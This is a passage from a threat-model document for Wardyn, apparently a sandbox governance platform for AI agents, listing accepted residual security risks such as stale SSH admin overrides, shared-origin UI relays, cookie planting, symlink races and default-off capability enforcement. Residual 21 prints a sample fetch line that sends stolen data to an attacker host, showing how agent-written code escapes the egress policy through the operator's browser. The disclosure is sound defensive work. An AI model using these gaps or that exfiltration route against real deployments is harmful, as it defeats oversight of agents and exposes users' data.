      - Admins, the admin token and local mode are exempt at the top of the resolver, so an admin still sat above the rows that would have bounded them.
      - The ceiling was attribution (now including `capability.grant.*` and `capability.enforcement.write`).
    - **v0.7 changes it PARTIALLY, and the partiality is the point.**
      - A second admin tier ships — `security_admin` (§1, boundary B11) — and it is a real separation of duty on one axis: governance authority (approvals of every kind, audit read and chain verify, capability grants and switches, governance profiles, session revocation, workspace egress, stopping any run) is now reachable WITHOUT the super admin's reach into runs, credential material or the host.
      - A security admin cannot attach to, take over, or mint a ticket for a foreign run; has their SSH keys stamped `user`; cannot sweep sandboxes.
      - They cannot update, delete, reassign or bind credential material to a workspace they do not own; and cannot promote anyone — `/access` is `operatorOnly` (asset #8).
      - Grant CRUD moved WITH them (`securityOps`), which is safe only because the resolver exempts `isOperator` alone, so no capability kind can widen either admin tier.
    - **What is still NOT separated:** the super admin tier is unbounded and trusted by design — it writes policy, site-config, secrets and the role map, and nothing above it offers more than attribution.
      - There is no per-resource permission model, no custom roles, and no tenant or org column.
      - One optional four-eyes rule exists, on three acts (`WARDYN_EGRESS_SECOND_HUMAN` for egress approvals, `WARDYN_CAPABILITY_SECOND_HUMAN` for Azure DevOps capability escalations, § "Four-eyes on egress approvals", and `WARDYN_GOVERNANCE_SECOND_HUMAN` for governance writes, § "Four-eyes on governance writes").
      - And all are bypassable by the admin token by design.
      - So: separation of duty BETWEEN the two admin tiers is shipped and testable; separation of duty WITHIN the super admin tier remains [`ROADMAP.md`](../ROADMAP.md)'s v1.0 item.
      - [`SECURITY.md`](../SECURITY.md) scopes its out-of-scope disclosure to match — an escalation ACROSS the `security_admin`/super-admin boundary, or a bypass of the four-eyes rule, is an in-scope report.

    </details>

#### Residual 14: attach tickets

- owner-or-admin — **moved DOWN since v0.5, deliberately NOT in the 403 list.**
- The WebSocket re-checks the ticket's own stamped role/principal at consume time, since the ticket-bearing lane never runs this gate (`handleAttachWS`).
- Attach tickets now carry a purpose, and a ticket minted for a purpose and spent at any other door is refused after it is burned; a terminal ticket with no purpose still opens the forward door.
- SSH tickets ride a header, never a URL.
- The CLI passes the ticket to ssh(1) in its child environment. That is acceptable because the ticket is single-use, lives 30 seconds and is spent before any SSH byte, so a copy read later is worthless. For this case that replaces the rule that a credential in a child's environment is a leak.
- `credential` and `tool_call` approvals stay ADMIN-TIER-only regardless of ownership (residual #17).
- And "admin tier" now means `isSecurityOperator`, which `authorizeUserDecision` consults BEFORE it looks at `Kind` or owner, so a `security_admin` decides any kind on any run.

#### Residual 14: sign-in device codes

- **the run's owner only** (`getRunForEntry`, the interactive-entry rule of #1476).
- Approving the verification page binds the approver's cloud identity to the owner's stored session, so a super admin on a person's run is refused `403 run_owner_only` and the security tier gets the byte-identical 404.
- The answer is only what a strict parse of the latest attempt finds in the sandbox-controlled pane, read once and bounded (the snapshot's 3 s, 64 KiB, stderr discarded, the exec always closed).
- And it is `waiting` only while an `aws sso login` process is running in the sandbox.
- The same exec checks that first and prints it on a line of its own ahead of the pane, read exactly, so pane text cannot stand in for it (`signInReadScript`).
- The process list is the sandbox's own, as the pane is.
- A sandbox that forges both gets a `waiting` answer whose link is still held to the IAM Identity Center hosts.
- No pane text or code is logged, stored or audited, and a run whose capture is audited answers `not_waiting` from that row, never from the stored blob.
- **A sign-in `wardynd` runs itself (`WARDYN_AWS_SIGNIN=server`).** Its link and code are answered only to the person who started it: every read and choice is keyed to the caller's own namespace, and another person's `sign_in_id` answers `none`.
- It is a device-code sign-in, as the sandbox sign-in is: whoever approves the code at AWS signs the session in, and the approval is not bound to the starter's Wardyn browser session.
- AWS returns the session to `wardynd`, through `WARDYN_DAEMON_PROXY_URL` where one is set, never to a browser or a sandbox. Wardyn stores the person's AWS session (access token, refresh token and client registration) in that person's own namespace and renews it; the pending sign-in's device code and client secret are kept in the same namespace until it ends, and no longer than the device code's expiry while waiting, 10 minutes after AWS lists the accounts while the person chooses, or 15 minutes after AWS returns the session while the portal is read; the store's daily expiry sweep removes a record nothing ended. None of them is in an answer or an audit row.
- At AWS the session can reach every account and role assigned to the person; the limit to one account and role is Wardyn's own (the provider's pin, which AWS must list for the session before it is stored, or a pair from the list AWS returned). Wardyn cannot end the session at AWS, and role credentials already issued last up to 12 hours.
- `wardynd` makes these AWS calls with no AWS credential of its own: anonymous, with no default credential chain.

#### Residual 14: secrets

- **self-service since v0.7** (migration `0050_secret_owned_by.sql`), so it is NOT in the 403 cluster above.
- Any signed-in human manages their OWN row, scoped by `secretOwnerFromRequest`.
- A member never reaches another principal's row (the store is namespaced per owner — `Secrets.For(owner)` cannot resolve it) nor the reserved model-credential names (refused for everyone, operator included).
- Cross-principal reads/deletes go through `?owner=` and stay operator-only.
- The LIST returns names only, never values, and is capability-narrowed (`handleListSecrets`, kind `secret`).

#### Residual 14: capability grants

- **`securityOps`, not `operatorOnly`** (`mountPermissionRoutes`): admin OR `security_admin`.
- So the tier that WRITES the rows is not the tier they BOUND — grants bound members, and the resolver exempts `isOperator` only.
- `/access` role mappings, by contrast, stay `operatorOnly` (asset #8): the second tier governs posture and cannot mint a tier.

#### Residual 14: kill

- **owner-or-admin, not open** (`getRunForInspectOrStop` → `ownsRunOrAdmin`): a member killing a run they did not create gets the byte-identical 404 a missing run would, audited `authz.denied` / `not_owner`.
- `ownsRunOrAdmin` is `isSecurityOperator`, so a `security_admin` may stop ANY run — deliberately: inspect-or-stop is the whole of that tier's warrant over a foreign run.

15. **SSH gateway's admin override is a bounded-stale stamp, not a live role check.**
    <details><summary>Details</summary>

    - Since `0043_ssh_key_role.sql` (v0.6), SSH authorization ([`docs/SSH.md`](../docs/SSH.md)) is `run.created_by == the connecting key's registered principal` OR (since 0.8.5, #1476, only on a run with no personal owner — an operator-owned service or local run) the key's `role` column reads `admin`.
    - ([`internal/api/sshgateway.go`](../internal/api/sshgateway.go)'s `sshAuth`; a fresh admin key on a person's run is refused `run_owner_only`).
    - But `role` is stamped at `POST /me/ssh-keys` time from the registering session's role, and `sshAuth` never consults the CURRENT role live.
    - `0046_ssh_key_role_checked_at.sql` narrows the staleness from unbounded to bounded.
    - Every successful OIDC login re-stamps BOTH `role` and `role_checked_at` for that principal's keys (`oidc.Config.OnLogin`, wired in [`cmd/wardynd/boot_deps.go`](../cmd/wardynd/boot_deps.go) to `store.RefreshSSHKeyRoles`).
    - And `sshAuth` and `sshCurrentKey` refuse the override once `role_checked_at` exceeds `WARDYN_SSH_ROLE_TTL` (default `24h`) — including when never stamped (`NULL`, infinitely stale, the fail-closed reading for every pre-`0046` row).
    - Still bounded-stale, never live.
    - One exception reaches a person's run: the helper of a live support grant is admitted on the SSH doors the owner ticked, with the same key role, cap and freshness checks and the run's governance, and the connection is re-checked on each keepalive.
    - A demoted admin's key keeps granting the override until their next login (re-stamping `role=user`), the TTL aging out on its own, or the key being deleted (`DELETE /me/ssh-keys/{fingerprint}`, `DELETE /people/{principal}/ssh-keys`, or session revocation).
    - A member's key never satisfies the override regardless of drift — only `role==admin` does, reachable only by holding the admin role at a stamping moment.
    - Audited distinctly (`ssh.authenticate` success carries `override:true` when the owner check failed and the role check passed; a TTL-refused attempt is an `ssh.authenticate` failure with its own reason string).
    - No in-place role-update endpoint exists; the re-register path is still immediate.
    - **Already-open SSH channels survive key removal.**
      - Registration timestamps are taken before reading the request body; `sshKeyRevocationRefusal` checks the session cutoff at authentication and before new channels, so an in-flight INSERT cannot escape revocation.
      - Session revocation now removes registered SSH keys along with API tokens.
      - `handleSSHConn` rechecks the authenticated key registration through `sshCurrentKey` before every new session or forwarding channel; deletion, changed registration or key material, unreadable storage and a stale or removed admin override refuse the new channel.
      - Existing shells, transfers and forwards continue until they close or the run is torn down.
      - Deleting a single API token still does not remove a key it registered, and the owner check has no role TTL.
      - See [SSH incident response](../docs/SSH.md#revoking-access-during-an-incident) for credential removal and affected-run termination.

    </details>

16. **SSH key fingerprint squatting has no self-service remediation.**
    - The `ssh_public_keys.fingerprint` primary key is GLOBAL by design — a key must authenticate to exactly one principal — so whoever `POST`s a public key FIRST owns that fingerprint forever.
    - And a first-mover can squat a key someone else also holds (most plausibly one whose public half is posted somewhere), permanently 409-ing the rightful holder.
    - The 409 message is deliberately generic — it does not confirm the key exists under another account — but that is a disclosure mitigation, not a fix.
    - The only remediation is operator-side and out of band (identity-verify the owner, then delete the squatted row — [`docs/SSH.md`](../docs/SSH.md#reclaiming-a-squatted-fingerprint)'s "Reclaiming a squatted fingerprint").
    - There is no dispute/ownership-transfer flow, and the freed fingerprint can be re-squatted immediately.
    - Low severity (SSH access to a run someone already owns).

17. **Member self-approval of a run's own `egress_domain` requests.**
    - v0.5's admin/member split lets a member `decide()` (`POST /approvals/{id}/approve|deny`) an approval on a run THEY OWN, but only when its `Kind` is `egress_domain`.
    - `credential` and `tool_call` stay admin-only regardless of ownership — self-deciding either would let a member self-mint a real credential (the shipped example policies' `github_token` grant ships `requires_approval: true`) or reopen the allowance `composer.Clamp`'s ceiling exists to bound.
    - The intentional residual: a member can self-approve a `wait_for_review` first-use host on their own run with no second human — `decided_by` gives ATTRIBUTION, not independent review.
    - **v0.6 narrows this, conditionally.**
      - With `egress_host` ENFORCED (residual #20 — it ships off), a member may decide an `egress_domain` approval only for a host they hold a grant for: `authorizeUserDecision` resolves it through `capSeamAllowed` and answers `403` otherwise, audited `authz.denied` / `capability_egress_host`.
      - A matching DENY bites even with the switch off.
      - A blunter lever — `WARDYN_EGRESS_SECOND_HUMAN=1`, § "Four-eyes on egress approvals" — refuses ANY self-approval outright.
      - They close different halves: enforce `egress_host` (or write the deny) to bound WHICH hosts a member may clear.
      - Set the ceiling policy's `first_use_approval` to `always_deny` (`composer.Clamp` takes the stricter of ceiling vs. proposal) where genuine third-party sign-off on ANY first-use domain is required — a grant makes the decision permissible, never independent.
      - On a deployment that has done neither — every deployment upgraded from 0.5 with no rows written — `wait_for_review` remains something the owning member clears themselves.

18. **The UI-sandbox gateway shares ONE browser origin across runs unless the deployment has wildcard DNS.**
    <details><summary>Details</summary>

    - In the default path mode (`WARDYN_UI_SANDBOX_ORIGIN_TEMPLATE` unset) every run's relayed apps are served from one origin under `/r/<run-id>/<app>/`, separated only by the relay cookie's `Path` scope.
    - Who is in path mode: wardynd and the Helm chart refuse it with SSO configured unless `WARDYN_ALLOW_UI_SANDBOX_SHARED_ORIGIN` (chart: `uiSandbox.acceptSharedOrigin`) accepts it. A deployment with no SSO still boots in it; the chart then prints a warning after install or upgrade.
    - That stops the browser ATTACHING run A's cookie to a request for run B — it is not an origin boundary.
    - Two apps open at once are same-origin, so one app's page can script the other's tab where it holds a window handle, and origin-scoped storage (`localStorage`, `IndexedDB`) is shared.
    - The console is out of reach either way (§4, B10).
    - **Who can put an app into that origin.**
      - Before 0.8 the answer was "anyone": the enter hand-off checked only that the ticket's principal owned the run.
      - So any user could mint a ticket for their OWN run and push a victim's browser through it by a link or an auto-submitted form (login CSRF), landing their app same-origin with the victim's own.
      - A service worker that app registered could also have claimed the whole origin with `Service-Worker-Allowed: /`.
      - Two controls close that:
        - **The enter ticket is bound to the browser that minted it** (`Server.handleUIBind`, `Server.uiTicketBound`).
          - Before the enter, the console fetches `/__wardyn/bind`, which sets an `HttpOnly`, `SameSite=Strict`, enter-scoped cookie holding an HMAC of the ticket.
          - Enter refuses a ticket without it, GET and POST alike, with the bad-ticket 403 and a `ui.authorize` / `denied` row, before the ticket is spent.
          - The bind answers only a fetch the browser labels `Sec-Fetch-Site: same-site` and, whenever `WARDYN_OIDC_REDIRECT_URL` is set, one whose `Origin` is that URL's scheme and host (on loopback, any of `localhost`/`127.0.0.1`/`[::1]` at its port).
          - An attacker's page gets no binding; a refused bind is audited as `ui.authorize` / `denied` with its reason.
          - It needs the console and the gateway on one site.
        - **A relayed service worker is capped at its own app's prefix** (`uiConfineServiceWorker`).
          - The relay removes `Service-Worker-Allowed` from every response and sets it to `/r/<run-id>/<app>/` on the worker-script fetch, so no worker can control `/`, the enter path, or another run's or app's prefix.
      - So an app now reaches a browser only through an enter that browser bound from its own console session: the human's own runs, or a run an admin chose to open.
      - The residual is what those apps can do to EACH OTHER inside that one browser profile.
      - **Bounds of the binding, stated:** it is a cookie, so code already running on the gateway's registrable domain (a relayed app in path mode, a sibling host) could plant one with `document.cookie` for a ticket whose binding it learned in its own browser — which needs that code already in the victim's browser, the very residual above.
      - With no `WARDYN_OIDC_REDIRECT_URL` (only possible without SSO) there is one principal, and the bind accepts any same-site fetch.
    - **What the one-site rule costs the console.**
      - The binding forces the console and the relay onto one registrable domain.
      - So the old answer to the header-only cookie residual (§4, "Sandbox-authored page reading the console session": give the relay a registrable domain of its own) is gone.
      - A relayed page's `document.cookie` can set a `Domain=<registrable domain>` cookie, and the browser sends it to the console.
      - The console's cookies (`wardyn_session`, `wardyn_oidc_state`, `wardyn_oidc_nonce`, `wardyn_oidc_pkce`) carry no `__Host-` prefix over plain HTTP, so nothing there rejects a planted one of the same name.
      - And the console reads it whenever the browser holds no live cookie of that name (signed out, expired, or mid-login).
      - That is login CSRF onto the CONSOLE, reachable from any relayed page — in host mode too, e.g. after an admin opens a user's run.
      - Under secure cookies the `__Host-` prefix closes it (next bullet group, #1258); it needs `Secure` and `Path=/`, so it cannot apply to plain-http `localhost`.
      - Closing the residual itself needs infrastructure Wardyn cannot supply.
      - Set `WARDYN_UI_SANDBOX_ORIGIN_TEMPLATE` to a per-run host (wildcard DNS + wildcard certificate) and each run gets its own origin, with an enter served on any other host refused outright.
      - That is the recommendation for any install with more than one user ([docs/OPERATIONS.md](../docs/OPERATIONS.md#ui-apps-with-more-than-one-user-use-host-mode), "UI apps with more than one user").
      - Which mode is running is published, not inferred — boot logs the shared-origin mode as a warning and `/healthz` carries `ui_sandbox.host_mode`.
    - **Inbound apps (rc.8).**
      - An app that names callers can be opened by a person who is not the run's owner, so in path mode the residual above would turn cross-user: a foreign app could script the caller's own apps.
      - So a browser ticket for a named caller who is not the owner is refused `inbound_needs_host_mode` unless host mode is on (`handleAppTicket`, [`internal/api/inbound_ticket.go`](../internal/api/inbound_ticket.go)).
      - The owner opens an app in either mode, and a caller with an inbound token works in either mode, because a bearer is never ambient and carries no cookie.
      - Host mode adds a cross-site check to every cookie session, inbound or not (`uiCrossSite`, [`internal/api/uigateway_inbound.go`](../internal/api/uigateway_inbound.go)).
      - A request must be same-origin, carry no fetch metadata, or be a top-level `GET` navigation, and an `Origin` it names must be its own.
      - It closes a foreign app on a sibling run's origin driving the caller's own editor session: a same-site WebSocket carries the cookie, and CORS does not cover a WebSocket.
      - Path mode serves every run from one origin, so the check is off there and the refusal above is the control.
    - **The console's own cookies (#1258).**
      - A relayed page is B1 code, and its `document.cookie` can set `Domain=<registrable domain>` cookies that the browser then sends to the console on any host under that domain.
      - Under secure cookies (TLS served directly, or `WARDYN_TLS_TERMINATED`) the console's session and sign-in cookies are `__Host-` cookies ([`internal/auth/oidc/cookies.go`](../internal/auth/oidc/cookies.go)).
      - The browser refuses one that carries a `Domain`, a `Path` other than `/`, or no `Secure`.
      - And the console never reads the unprefixed names, so a planted session or sign-in state is not login CSRF onto the console.
      - The prefix forces `Path=/`, so under `WARDYN_BASE_PATH` a same-host neighbour receives the cookies; it already shares the console's origin, so this adds nothing.
      - Two bounds remain.
      - Over plain HTTP a browser refuses `__Host-`, so the unprefixed names stay and any host under the domain can plant them.
      - That posture is for a loopback or single-host install only ([OPERATIONS.md](../docs/OPERATIONS.md#console-cookies-under-tls), "Console cookies under TLS").
      - And cookies ignore ports, so a path-mode gateway on the console's own hostname serves pages that can set a host-only `__Host-wardyn_session` for that hostname.
      - The relay strips and drops every `wardyn_*` cookie, `__Host-` spellings included, in both directions, but a page's own script is outside the relay's reach.
      - Only a gateway on a hostname of its own closes that.
      - Boot says so: with secure cookies on and a path-mode gateway whose `WARDYN_UI_SANDBOX_ADVERTISE` host equals the console's (the host of `WARDYN_OIDC_REDIRECT_URL`), wardynd logs a warning naming the remedy.
      - Give the gateway its own hostname, or set `WARDYN_UI_SANDBOX_ORIGIN_TEMPLATE` (`uiGatewaySharesConsoleHostWarning`, [`cmd/wardynd/boot_posture.go`](../cmd/wardynd/boot_posture.go); #1269).
      - It is a warning, not a refusal: the advertised URL is advisory, so boot cannot tell that it is what a browser reaches.
    - **Plain `http://` OIDC issuer (#1970):** refused only under secure cookies (`plaintextIssuerRefusal`); `WARDYN_TLS_TERMINATED` is operator-set, not derived; `mesh` opt-out: internal only.

    </details>

19. **A UI-app session is not recorded, except a desktop's screen — only that it happened.**
    <details><summary>Details</summary>

    - Session recording (tmux, the PTY recorder, `internal/secretmask` masking, the asciicast upload) covers the terminal lanes: browser attach and SSH shells.
    - **None of it is on the relay path**, by design — the relay carries an interactive app's HTTP traffic, neither maskable by a verbatim-match masker nor replayable as a cast.
    - So Wardyn captures no keystrokes, no page content and no request or response bodies, and no screen but a desktop's at recording level `screen_actions` ([4.1](#41-output-masking-and-the-paths-it-does-not-cover)).
    - What lands in the append-only log is `ui.authorize` / `ui.start` / `ui.open` / `ui.close` with the app, the port and the duration.
    - Those actions are deliberately NOT `session.attach`, so a relay session can never surface in the recording picker as though a replay existed.
    - The console lane states its own no-recording line in the product ([`docs/design/ui-sandboxes-prompt.md`](../docs/design/ui-sandboxes-prompt.md)), not only here.
    - A deployment needing "everything a human did inside a run is replayable" does not have that for a run whose policy declares `ui_apps`.
    - **The gap is wider than the relay** — the same already holds for `ssh -L` to a port plus a local client ([`docs/SSH.md`](../docs/SSH.md#recording), "Recording").
      - On every SSH-gateway-enabled run, `ssh.exec` records only `argv`/`exit` and `ssh.sftp.transfer` only a byte count.
      - The command's stdout/stderr and the sftp payload are never captured. Since 0.9 `ssh.sftp.transfer` meters both directions, and a sync session writes `ssh.sync.transfer`; both carry byte counts only ([`docs/SSH.md`](../docs/SSH.md)'s "Audit actions").
      - Neither substitutes for replay, and no per-lane refusal blocks exec/sftp on a run whose policy also demands replay — the two can be declared together and silently leave that portion unreplayable.

    </details>

20. **Capability enforcement is off until an admin turns it on, and three narrower gaps sit underneath that default.**
    <details><summary>Details</summary>

    - The v0.6 permissioning pillar (§4.3) is a real authorization control, published here because its shipped posture is deliberately permissive:
      - **Every enforcement switch ships OFF.**
        - An absent `capability_enforcement` row means *not enforced*, so an upgraded 0.5 deployment behaves exactly as it did until an admin flips a kind on, one at a time.
        - Fail-OPEN as a default, traded for an upgrade that changes nothing — so "Wardyn has per-capability permissioning" is never by itself a statement about a deployment's posture.
        - One value is the exception: `feature:custom_component` (0.8.9) is allowed while `feature` is unenforced, so an upgrade with no rows DOES change something — every member may define components until a deny row names the value (residual #64).
        - `GET /permissions` (admin) and `GET /me/capabilities` (member) report which kinds are actually enforced; deny rows are the on-ramp that works with every switch still off.
      - **A `group` DENY is evaluated as a REFUSAL when the caller's group snapshot cannot answer — not evaporated (v0.7 closed the fail-open).**
        - Group membership is snapshotted at LOGIN into the signed session cookie, capped at 2048 bytes and dropped from the sorted end (`maxSessionGroupsBytes`, [`internal/auth/oidc/derive.go`](../internal/auth/oidc/derive.go)).
        - Two shapes reach v0.7.
        - A CURRENT cookie whose group list was dropped at that cap (or an IdP that never sent the claim — an Entra groups overage).
        - And a pre-0.7 API TOKEN, which never recorded whether its snapshot was complete (`apiTokenAuth` reads that NULL marker as truncated, migration `0052`).
        - A pre-0.7 COOKIE is not one of them, and that is worth stating precisely because the older text implied it was.
        - `SessionCodecVersion` is stamped by `encodeSession` and `decodeSession` requires an EXACT match, so a payload carrying a different version — or none, which is every pre-0.7 cookie — is `ErrInvalidSession`, not a half-trusted session.
        - `Middleware` falls through with no principal, the browser is bounced to sign in, and `CallbackHandler` mints a current cookie.
        - **The 0.6 → 0.7 upgrade therefore costs every signed-in human exactly ONE re-login**, and the compare is exact rather than `<` on purpose.
        - Under `<`, an OLD binary in a rolling upgrade would accept a NEW cookie and read its unknown fields as zero, which is the same fail-open the version exists to prevent.
        - So a mixed-version rollout (a Helm rollout with both versions serving) costs logins — repeated, until it completes — never containment.
        - In the shapes that DO reach v0.7 the group's rows, including its denies, are missing from the caller's subject set.
        - Through v0.6 a clean scan then read as permission, and with the kind unenforced it resolved allow-by-default.
        - Since v0.7 `capScan` asks `capUnresolvableGroupDeny` whenever the snapshot is unanswerable, and reports the deny it cannot rule out.
        - A group snapshot that cannot be answered may be hiding a group DENY, and a deny beats an allow.
        - The refusal is SCOPED to deployments that actually hold a group deny row of that kind, so an upgrade with no such rows still changes nothing.
        - And it sits ABOVE the enforcement switch (`capAllowed` evaluates deny before `capBatch.enforced`), so an unenforced kind no longer rescues the request.
        - **What remains open** is the reachability, not the resolution.
        - The caller still cannot USE their group grants until they sign in again or re-mint.
        - The condition reports distinctly as `groups_snapshot_stale` on `GET /me/capabilities` rather than as "holds no groups".
        - And a deny that must bite on an ALLOW-shaped path is still best written against the **user** (lowercased OIDC `sub` or email).
      - **`PUT /permissions/enforcement` is a full-map replace whose optimistic-concurrency guard is opt-in.**
        - `If-Match`/ETag ship (0.6), but a caller that never sends `If-Match` replaces the whole map.
        - An omitted kind means *off*, so a stale admin tab or two concurrent admins silently turn an enforced kind back off — the fail-open direction — and get `200`.
        - Bounded by attribution, not prevention: every write emits `capability.enforcement.write`.
        - Re-fetch `GET /permissions` before writing.
      - **Admin-authored values are never narrowed, by doctrine.**
        - A stored policy, a workspace's own requirements, scan-seeded hosts and the model provider's own egress reach a member's run untouched however few grants they hold.
        - The intended contract (residual #14 remains the frame), not a bypass — but read a capability as bounding *authorship*, not *reach*.

    </details>

21. **The UI-sandbox relay is a browser-pivot egress channel, un-analyzed in that direction** (residual #18 covers the cross-run scripting direction).
    <details><summary>Details</summary>

    - `handleUIRelay` ([`internal/api/uigateway.go`](../internal/api/uigateway.go)) adds "no new network path out of the sandbox" — true for the netns.
    - But the served HTML/JS runs in the **operator's own browser**, which Wardyn does not confine: `fetch(attacker, {mode:'no-cors', body:stolen})` from sandbox-authored JS reaches the open internet outside `wardyn-proxy` and any egress policy.
    - The relay deliberately sets no CSP or `X-Frame-Options` (`UIGatewayHandler`: "this origin serves the sandbox's own app, and the console's policy would break it"), and audit records only `ui.authorize`/`ui.open`/`ui.close` (residual #19).
    - **Operator acknowledgment:** opening a run's UI app runs that run's (agent-authored, possibly prompt-injected) code in your browser, with your browser's network reach.
    - A `Content-Security-Policy: connect-src 'self'` would narrow, not close, this — it stops in-page `fetch`/`XHR`/WebSocket egress but not navigation or a form submit — and is not implemented.
    - **Inbound callers (rc.8).**
      - A person an inbound app names opens it in their own browser, so the same acknowledgement holds for them: the app's code runs with that caller's network reach.
      - That is why a named caller who is not the owner needs host mode (residual #18).
      - The app's operator named its callers and each call is recorded: `inbound.allow` and `inbound.deny` rows carry the caller, the app, the method and the path, never the query.
      - The `inbound` grant decides who may declare a port, not whom they may name: a granted person may name any person, group or service as a caller. An administrator limits the callers only by writing the app and its callers into a ceiling or a stored policy.
      - The run's 8 gateway connections are shared by all its apps and callers, so callers holding them can make the owner's other apps on that run wait, or answer 503.
      - A call keeps the run alive and thaws a paused one, which is intended for a service.
      - The first connection may start the owner's launcher, which the owner declared.

    </details>

22. **The UI-relay's session cookie re-asserts ownership and revocation every 30 seconds; only a role demotion waits for the TTL.**
    - `uiSessionTTL` is 8 hours (`WARDYN_UI_SANDBOX_SESSION_TTL`); the cookie is minted once at `handleUIEnter` against the caller's role at that moment.
    - Every 30 seconds (`uiReassertInterval`, `uiSessionStillAuthorized`) the relay re-checks, per request, that the principal may still enter the run, that no revocation postdates the session, and that a portal grant is live; an upgraded WebSocket is checked only at its start, except an inbound-token stream (rc.8: re-checked at most every 30 s; residual #98).
    - Demoting an admin does not end their cookie: its role is a login-time snapshot, so it keeps the admin's reach until the TTL lapses or the run stops.

23. **The shipped default deployment collapses the audited insider into the trusted operator.**
    - §1 treats "Platform operator / SRE" as trusted and out of scope and "Malicious insider (developer)" as the audited adversary — the SAME person on the topology Wardyn ships today.
    - `make setup`'s flagship path runs `wardynd` in no-auth local mode on an empty admin token ([`docs/ENV.md`](../docs/ENV.md)'s `WARDYN_ADMIN_TOKEN` row: an empty token plus a loopback bind auto-enables it), so the governed developer IS the platform operator.
    - They hold the Docker host the "append-only" audit trail lives on (`docker compose down -v` deletes it outright — [`docs/OPERATIONS.md`](../docs/OPERATIONS.md#state-stores)'s "State stores": "Lose any of them and the loss is permanent") and edit policy/enforcement as their own admin.
    - Every insider-attribution claim elsewhere here is void under that topology unless said out loud: **the residual-#9 insider-admin exclusion is not a corner case on the laptop default — it is the norm**.
    - The fix is the multi-user central-control-plane topology ([`docs/OPERATIONS.md`](../docs/OPERATIONS.md#multi-user-who-can-change-what)'s "Multi-user: who can change what"); nothing in the product enforces that separation exists.

24. **`TestAuthzMatrix`'s "cannot go stale" invariant does not cover the UI-sandbox gateway.**
    - `chi.Walk` only discovers routes on `srv.router`, so a route living on a different `http.Handler` is invisible to the matrix.
    - The matrix's own coverage-boundary comment ([`internal/api/authz_test.go`](../internal/api/authz_test.go)) names both separate listeners, the SSH gateway and `UIGatewayHandler`, and says a green matrix says nothing about their authorization.
    - `UIGatewayHandler` is wired as its own listener/handler, never registered on `srv.router`, so the matrix does not discover it.
    - What remains is that limit, not a live authorization hole: the matrix cannot discover a route on the UI gateway's own router, and that surface's authorization is pinned only by its own tests in `uigateway_test.go`, the same relationship `sshgateway_test.go` has to the SSH exclusion.
    - A future route on the UI gateway's own router would escape the matrix — the failure mode `TestAuthzMatrix` exists to prevent everywhere else — and only those separate tests would catch it.

25. **A member-authored mount's bind is still not atomic with its check (TOCTOU), and the residual is accepted, not closed.**
    - The gate re-resolves the source with `EvalSymlinks` in the docker driver immediately before `ContainerCreate` — as late as this process can look.
    - But validate and create remain two operations, exactly the window `ValidateMountSource`'s own residual note publishes for OPERATOR mounts.
    - The driver records the path each host folder resolved to at create. It compares it again right before the agent container starts and at every later start of a kept one, and refuses a folder that moved. A container from before that record starts with a logged warning.
    - The engine still resolves the source itself after that comparison. Whoever can rename files above the source can swap it for a symlink inside that window: a member with local root, or a sandbox that holds a writable mount of a parent folder. We do not claim to defeat it.
    - So don't mount a folder writable in one run while another run mounts a folder inside it.
    - The roots (**operator/MDM-set**) and the credential-dotfile deny-list (matched on the **post-`EvalSymlinks` real path**) protect the mount target at **CHECK TIME only**.
    - The container runtime is handed the original source path and resolves it again itself, and no open directory handle ties that later lookup to the target the checks resolved.
    - So a source swapped after the checks is held to neither the roots nor the deny-list: a won race can bind a path outside the roots or a credential directory. That is the accepted, host-side race, and the host is the trust boundary.
    - The tests pin the ORDERING this depends on; the race itself is not deterministically testable and no test claims to cover it.
    - The env-as-code write (`POST /workspaces/{id}/env-as-code/write`) re-checks the directory it opened through `/proc/self/fd` on Linux; on a daemon host without it (macOS, Windows) a source swapped between that write's path check and its open is not re-checked.

26. **A reckless member root is a boot WARNING, not a boot refusal.**
    - Setting `WARDYN_USER_WORKSPACE_ROOTS` (or a `_MAP` entry, or `WARDYN_USER_WRITABLE_ROOTS`) to `/` or the daemon's own `$HOME` leaves the dotfile deny-list as the ONLY thing between a member and the operator's credentials.
    - And `wardynd` logs that at boot and starts anyway, matching the `LocalMode`-on-unspecified-bind WARN precedent.
    - A deliberate decision (design O4) and the un-bounded corner of residual #25: a member already local-root on such a box is bounded by the deny-list alone.
    - A malformed root DOES refuse boot — an allowlist silently misparsed is worse than one merely wide.
    - Point the roots at a dedicated projects directory; the fail-closed default (unset = no member host mounts) is what a deployment that ignores this gets.

27. **`workspace_owner` makes cross-user admin access visible; it does not gate it.**
    - An admin reaching a member's owned workspace is authorized by design (`ownsWorkspaceOrAdmin` short-circuits on `isOperator`) — support and offboarding need it.
    - v0.6 adds attribution, not separation of duties: the audit actor stays the ADMIN's own principal (never the member's — no impersonation; delegation is recorded as delegation, pinned by `TestWorkspaceOwner_NoImpersonation`) and every such event carries `workspace_owner`.
    - Nothing asks a second human to approve it, nothing notifies the member, and an admin who can rewrite the audit store at the database level is bounded only by the hash chain's tamper-EVIDENCE (§4.5).
    - The workspace-noun instance of residual #14's one-operator-tier, bounded the same way.

28. **A configured `WARDYN_TRUSTED_CA_FILE` makes the corporate middlebox a trusted issuer for `wardynd`, every proxy sidecar, and every sandbox — not merely tolerated on one hop.**
    - The bundle is additive to the system roots, so while the knob is set the middlebox can read and rewrite anything those paths send over TLS.
    - `wardynd`'s own OIDC discovery, GitHub App transport and audit-webhook calls (all on the one mutated `http.DefaultTransport`).
    - The proxy sidecar's egress (forward) transport. Its control-plane connection to `wardynd` is excluded: it trusts only `wardynd`'s own internal CA, never the system roots or this bundle (B6).
    - And — because `runner.InstallSandboxTrustedCA` appends the same PEM into the sandbox's CA trust — the agent's TLS clients on a passthrough (non-MITM'd) CONNECT tunnel.
    - Wardyn's own inspection/masking (the `llm_inspection` guardrail, the per-run MITM CA) sits INSIDE that envelope, not above it.
    - There is no certificate pinning anywhere this trust applies — the bound is scope, not depth.
    - The PEM is operator-set at process boot only (read once, never a `SiteConfig` field an admin API write or a member could reach, never agent-reachable), additive rather than a replacement.
    - And it is named in [`docs/OPERATIONS.md`](../docs/OPERATIONS.md) and [`docs/adoption/corp-image-authoring.md`](../docs/adoption/corp-image-authoring.md).
    - A BYOI base missing every system CA-bundle path loses public trust for its OpenSSL-shaped clients entirely once this is set (residual #13 sharpened) — a named, accepted ceiling, not a gap.

29. **A person's model credential is disclosed to whatever host an admin nominates as the provider's internal gateway.**
    <details><summary>Details</summary>

    - A model provider's `base_url` (`PUT /model-providers`, admin-only; `Proxy.vetTrustedHost`/`Proxy.gatewayTarget`) re-points, at a control-plane-authored host — never agent-reachable — the api-key lane AND a Claude-subscription provider's runs (`providerSubscriptionBase`).
